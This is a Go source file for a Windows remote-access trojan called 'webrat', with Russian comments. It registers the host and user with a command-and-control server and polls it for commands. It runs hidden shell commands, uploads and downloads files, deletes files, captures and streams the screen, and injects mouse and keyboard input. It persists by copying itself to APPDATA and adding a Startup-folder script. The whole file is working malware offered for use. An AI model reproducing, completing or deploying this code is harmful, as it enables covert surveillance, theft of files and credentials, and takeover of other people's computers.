package main

import (
	"bytes"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"image"
	"image/jpeg"
	"io"
	"net/http"
	"os"
	"os/exec"
	"path/filepath"
	"sort"
	"strings"
	"sync"
	"sync/atomic"
	"syscall"
	"time"
	"unsafe"
)

var (
	c2    = "http://127.0.0.1:3000"
	key   = "123"
	tag   = "default"
	build = "dev"
)

var httpc = &http.Client{Timeout: 25 * time.Second}

type cmd struct {
	CID  string `json:"cid"`
	Type string `json:"type"`
	Arg  string `json:"arg"`
	Data string `json:"data"`
}

type pollResp struct {
	Commands []cmd `json:"commands"`
	Stream   bool  `json:"stream"`
	Scale    int   `json:"scale"`
	Error    string `json:"error"`
}

type inputEvt struct {
	Type string  `json:"type"`
	X    float64 `json:"x"`
	Y    float64 `json:"y"`
	Key  string  `json:"key"`
	Text string  `json:"text"`
}

type fileEnt struct {
	Name  string `json:"name"`
	Dir   bool   `json:"dir"`
	Size  int64  `json:"size"`
	Mtime int64  `json:"mtime"`
}

var (
	idMu sync.RWMutex
	id   string
)

func getID() string {
	idMu.RLock()
	defer idMu.RUnlock()
	return id
}

func setID(v string) {
	idMu.Lock()
	id = v
	idMu.Unlock()
}

var (
	streamOn    atomic.Bool
	streamScale atomic.Int32
)

func base() string { return strings.TrimRight(c2, "/") }

func post(p string, body any) ([]byte, error) {
	var rd io.Reader
	if body != nil {
		b, err := json.Marshal(body)
		if err != nil {
			return nil, err
		}
		rd = bytes.NewReader(b)
	}
	req, err := http.NewRequest("POST", base()+p, rd)
	if err != nil {
		return nil, err
	}
	req.Header.Set("x-key", key)
	req.Header.Set("content-type", "application/json")
	res, err := httpc.Do(req)
	if err != nil {
		return nil, err
	}
	defer res.Body.Close()
	return io.ReadAll(res.Body)
}

func postRaw(p string, data []byte, hdr map[string]string) error {
	req, err := http.NewRequest("POST", base()+p, bytes.NewReader(data))
	if err != nil {
		return err
	}
	req.Header.Set("x-key", key)
	req.Header.Set("content-type", "application/octet-stream")
	for k, v := range hdr {
		req.Header.Set(k, v)
	}
	res, err := httpc.Do(req)
	if err != nil {
		return err
	}
	io.Copy(io.Discard, res.Body)
	res.Body.Close()
	return nil
}

// ---- winapi ----

var (
	user32 = syscall.NewLazyDLL("user32.dll")
	gdi32  = syscall.NewLazyDLL("gdi32.dll")

	procSetProcessDPIAware = user32.NewProc("SetProcessDPIAware")
	procGetDC              = user32.NewProc("GetDC")
	procReleaseDC          = user32.NewProc("ReleaseDC")
	procGetSystemMetrics   = user32.NewProc("GetSystemMetrics")
	procSetCursorPos       = user32.NewProc("SetCursorPos")
	procMouseEvent         = user32.NewProc("mouse_event")
	procKeybdEvent         = user32.NewProc("keybd_event")
	procVkKeyScanW         = user32.NewProc("VkKeyScanW")

	procCreateCompatibleDC     = gdi32.NewProc("CreateCompatibleDC")
	procCreateCompatibleBitmap = gdi32.NewProc("CreateCompatibleBitmap")
	procSelectObject           = gdi32.NewProc("SelectObject")
	procStretchBlt             = gdi32.NewProc("StretchBlt")
	procSetStretchBltMode      = gdi32.NewProc("SetStretchBltMode")
	procSetBrushOrgEx          = gdi32.NewProc("SetBrushOrgEx")
	procGetDIBits              = gdi32.NewProc("GetDIBits")
	procDeleteObject           = gdi32.NewProc("DeleteObject")
	procDeleteDC               = gdi32.NewProc("DeleteDC")
)

type bmiHeader struct {
	Size          uint32
	Width         int32
	Height        int32
	Planes        uint16
	BitCount      uint16
	Compression   uint32
	SizeImage     uint32
	XPelsPerMeter int32
	YPelsPerMeter int32
	ClrUsed       uint32
	ClrImportant  uint32
}

func screen() (int, int) {
	w, _, _ := procGetSystemMetrics.Call(0)
	h, _, _ := procGetSystemMetrics.Call(1)
	return int(w), int(h)
}

// grab снимает экран и сразу уменьшает его силами GDI (StretchBlt),
// а не по-пиксельным циклом в Go.
func grab(scale int) ([]byte, error) {
	if scale < 1 {
		scale = 1
	}
	w, h := screen()
	if w < 2 || h < 2 {
		return nil, fmt.Errorf("нет дисплея")
	}

	hdc, _, _ := procGetDC.Call(0)
	if hdc == 0 {
		return nil, fmt.Errorf("нет dc")
	}
	defer procReleaseDC.Call(0, hdc)

	ow, oh := w/scale, h/scale
	if ow < 1 {
		ow = 1
	}
	if oh < 1 {
		oh = 1
	}

	mdc, _, _ := procCreateCompatibleDC.Call(hdc)
	if mdc == 0 {
		return nil, fmt.Errorf("нет mdc")
	}
	defer procDeleteDC.Call(mdc)

	bmp, _, _ := procCreateCompatibleBitmap.Call(hdc, uintptr(ow), uintptr(oh))
	if bmp == 0 {
		return nil, fmt.Errorf("нет bmp")
	}
	defer procDeleteObject.Call(bmp)

	old, _, _ := procSelectObject.Call(mdc, bmp)

	procSetStretchBltMode.Call(mdc, 4) // HALFTONE
	procSetBrushOrgEx.Call(mdc, 0, 0, 0)

	// SRCCOPY | CAPTUREBLT
	if ok, _, _ := procStretchBlt.Call(mdc, 0, 0, uintptr(ow), uintptr(oh), hdc, 0, 0, uintptr(w), uintptr(h), 0x40CC0020); ok == 0 {
		return nil, fmt.Errorf("stretchblt failed")
	}

	// GetDIBits требует, чтобы битмап НЕ был выбран в DC.
	if old != 0 {
		procSelectObject.Call(mdc, old)
	}

	hdr := bmiHeader{Size: 40, Width: int32(ow), Height: -int32(oh), Planes: 1, BitCount: 32}
	raw := make([]byte, ow*oh*4)
	if ok, _, _ := procGetDIBits.Call(mdc, bmp, 0, uintptr(oh), uintptr(unsafe.Pointer(&raw[0])), uintptr(unsafe.Pointer(&hdr)), 0); ok == 0 {
		return nil, fmt.Errorf("GetDIBits failed")
	}

	img := image.NewRGBA(image.Rect(0, 0, ow, oh))
	for y := 0; y < oh; y++ {
		s := y * ow * 4
		d := y * img.Stride
		for x := 0; x < ow; x++ {
			img.Pix[d] = raw[s+2]
			img.Pix[d+1] = raw[s+1]
			img.Pix[d+2] = raw[s]
			img.Pix[d+3] = 255
			s += 4
			d += 4
		}
	}

	var out bytes.Buffer
	if err := jpeg.Encode(&out, img, &jpeg.Options{Quality: 62}); err != nil {
		return nil, err
	}
	return out.Bytes(), nil
}

func captureLoop() {
	for {
		if !streamOn.Load() {
			time.Sleep(150 * time.Millisecond)
			continue
		}
		cur := getID()
		if cur == "" {
			time.Sleep(150 * time.Millisecond)
			continue
		}
		sc := int(streamScale.Load())
		if sc < 1 {
			sc = 2
		}
		if buf, err := grab(sc); err == nil && len(buf) > 0 {
			postRaw("/api/agent/frame", buf, map[string]string{"x-id": cur})
		}
		time.Sleep(55 * time.Millisecond)
	}
}

func moveTo(x, y int) { procSetCursorPos.Call(uintptr(x), uintptr(y)) }

func clickAt(x, y int, right bool) {
	moveTo(x, y)
	down, up := uintptr(0x0002), uintptr(0x0004)
	if right {
		down, up = 0x0008, 0x0010
	}
	procMouseEvent.Call(down, 0, 0, 0, 0)
	procMouseEvent.Call(up, 0, 0, 0, 0)
}

var vk = map[string]uintptr{
	"Enter": 0x0D, "Backspace": 0x08, "Tab": 0x09, "Escape": 0x1B, " ": 0x20,
	"ArrowLeft": 0x25, "ArrowUp": 0x26, "ArrowRight": 0x27, "ArrowDown": 0x28,
	"Delete": 0x2E, "Home": 0x24, "End": 0x23, "PageUp": 0x21, "PageDown": 0x22,
	"Shift": 0x10, "Control": 0x11, "Alt": 0x12, "Meta": 0x5B,
}

func keyPress(name string) {
	code, ok := vk[name]
	if !ok {
		r := []rune(name)
		if len(r) != 1 {
			return
		}
		v, _, _ := procVkKeyScanW.Call(uintptr(r[0]))
		if v == 0xFFFF {
			return
		}
		code = uintptr(byte(v))
	}
	procKeybdEvent.Call(code, 0, 0, 0)
	procKeybdEvent.Call(code, 0, 2, 0)
}

func typeText(s string) {
	for _, r := range s {
		v, _, _ := procVkKeyScanW.Call(uintptr(r))
		if v == 0xFFFF {
			continue
		}
		code := uintptr(byte(v))
		shift := byte(v>>8)&1 == 1
		if shift {
			procKeybdEvent.Call(0x10, 0, 0, 0)
		}
		procKeybdEvent.Call(code, 0, 0, 0)
		procKeybdEvent.Call(code, 0, 2, 0)
		if shift {
			procKeybdEvent.Call(0x10, 0, 2, 0)
		}
	}
}

// ---- файлы и shell ----

func sh(arg string) string {
	c := exec.Command("cmd", "/c", arg)
	c.SysProcAttr = &syscall.SysProcAttr{HideWindow: true}
	out, err := c.CombinedOutput()
	text := strings.TrimSpace(string(out))
	if err != nil && text == "" {
		text = err.Error()
	}
	if text == "" {
		text = "(пусто)"
	}
	if len(text) > 400000 {
		text = text[:400000]
	}
	return text
}

func ls(dir string) ([]fileEnt, error) {
	ents, err := os.ReadDir(dir)
	if err != nil {
		return nil, err
	}
	out := make([]fileEnt, 0, len(ents))
	for _, e := range ents {
		info, err := e.Info()
		if err != nil {
			continue
		}
		out = append(out, fileEnt{Name: e.Name(), Dir: e.IsDir(), Size: info.Size(), Mtime: info.ModTime().UnixMilli()})
	}
	sort.SliceStable(out, func(i, j int) bool {
		if out[i].Dir != out[j].Dir {
			return out[i].Dir
		}
		return strings.ToLower(out[i].Name) < strings.ToLower(out[j].Name)
	})
	return out, nil
}

func persist() {
	self, err := os.Executable()
	if err != nil {
		return
	}
	dir := filepath.Join(os.Getenv("APPDATA"), "webrat")
	if dir == "webrat" {
		dir = filepath.Join(os.TempDir(), "webrat")
	}
	if err := os.MkdirAll(dir, 0o755); err != nil {
		return
	}
	dst := filepath.Join(dir, "webrat.exe")
	if filepath.Clean(self) != filepath.Clean(dst) {
		src, err := os.Open(self)
		if err == nil {
			out, err := os.Create(dst)
			if err == nil {
				io.Copy(out, src)
				out.Close()
			}
			src.Close()
		}
	}
	startup := filepath.Join(os.Getenv("APPDATA"), "Microsoft", "Windows", "Start Menu", "Programs", "Startup")
	if startup != "" {
		os.WriteFile(filepath.Join(startup, "webrat.cmd"), []byte("@echo off\r\nstart \"\" /min \""+dst+"\"\r\n"), 0o644)
	}
}

func handle(c cmd) {
	var data string
	var err error

	switch c.Type {
	case "shell":
		data = sh(c.Arg)
	case "ls":
		var items []fileEnt
		items, err = ls(c.Arg)
		if err == nil {
			b, _ := json.Marshal(items)
			data = string(b)
		}
	case "dl":
		var b []byte
		b, err = os.ReadFile(c.Arg)
		if err == nil {
			if len(b) > 8*1024*1024 {
				data = "__too_big__"
			} else {
				data = base64.StdEncoding.EncodeToString(b)
			}
		}
	case "up":
		var b []byte
		b, err = base64.StdEncoding.DecodeString(c.Data)
		if err == nil {
			err = os.MkdirAll(filepath.Dir(c.Arg), 0o755)
			if err == nil {
				err = os.WriteFile(c.Arg, b, 0o644)
			}
			if err == nil {
				data = fmt.Sprintf("записано %d б", len(b))
			}
		}
	case "rm":
		err = os.RemoveAll(c.Arg)
		if err == nil {
			data = "удалено"
		}
	case "mv":
		if strings.TrimSpace(c.Data) == "" {
			err = fmt.Errorf("нет пути назначения")
			break
		}
		err = os.Rename(c.Arg, c.Data)
		if err == nil {
			data = "переименовано"
		}
	case "mkdir":
		err = os.MkdirAll(c.Arg, 0o755)
		if err == nil {
			data = "создано"
		}
	case "shot":
		var b []byte
		b, err = grab(2)
		if err == nil {
			data = base64.StdEncoding.EncodeToString(b)
		}
	case "input":
		var ev inputEvt
		if json.Unmarshal([]byte(c.Arg), &ev) == nil {
			w, h := screen()
			switch ev.Type {
			case "move":
				moveTo(int(ev.X*float64(w)), int(ev.Y*float64(h)))
			case "click":
				clickAt(int(ev.X*float64(w)), int(ev.Y*float64(h)), false)
			case "rclick":
				clickAt(int(ev.X*float64(w)), int(ev.Y*float64(h)), true)
			case "key":
				keyPress(ev.Key)
			case "text":
				typeText(ev.Text)
			}
			data = "ok"
		}
	default:
		data = "неизвестная команда"
	}

	if err != nil {
		post("/api/agent/result", map[string]any{"id": getID(), "cid": c.CID, "ok": false, "data": err.Error()})
		return
	}
	post("/api/agent/result", map[string]any{"id": getID(), "cid": c.CID, "ok": true, "data": data})
}

func main() {
	procSetProcessDPIAware.Call()
	persist()
	go captureLoop()

	for {
		host, _ := os.Hostname()
		osName := "windows " + os.Getenv("PROCESSOR_ARCHITECTURE")
		user := os.Getenv("USERNAME")
		res, err := post("/api/agent/register", map[string]any{
			"id": getID(), "host": host, "os": osName, "user": user, "tag": tag, "build": build,
		})
		if err != nil {
			time.Sleep(5 * time.Second)
			continue
		}
		var reg struct{ ID string `json:"id"` }
		json.Unmarshal(res, &reg)
		if reg.ID == "" {
			time.Sleep(5 * time.Second)
			continue
		}
		setID(reg.ID)

		for {
			res, err := post("/api/agent/poll", map[string]any{"id": getID(), "tag": tag})
			if err != nil {
				streamOn.Store(false)
				time.Sleep(2 * time.Second)
				continue
			}
			var pr pollResp
			if json.Unmarshal(res, &pr) != nil || pr.Error == "unknown" {
				break
			}
			for _, c := range pr.Commands {
				handle(c)
			}
			streamOn.Store(pr.Stream)
			if pr.Scale > 0 {
				streamScale.Store(int32(pr.Scale))
			}
			if pr.Stream {
				time.Sleep(40 * time.Millisecond)
			} else {
				time.Sleep(250 * time.Millisecond)
			}
		}
		streamOn.Store(false)
		time.Sleep(2 * time.Second)
	}
}
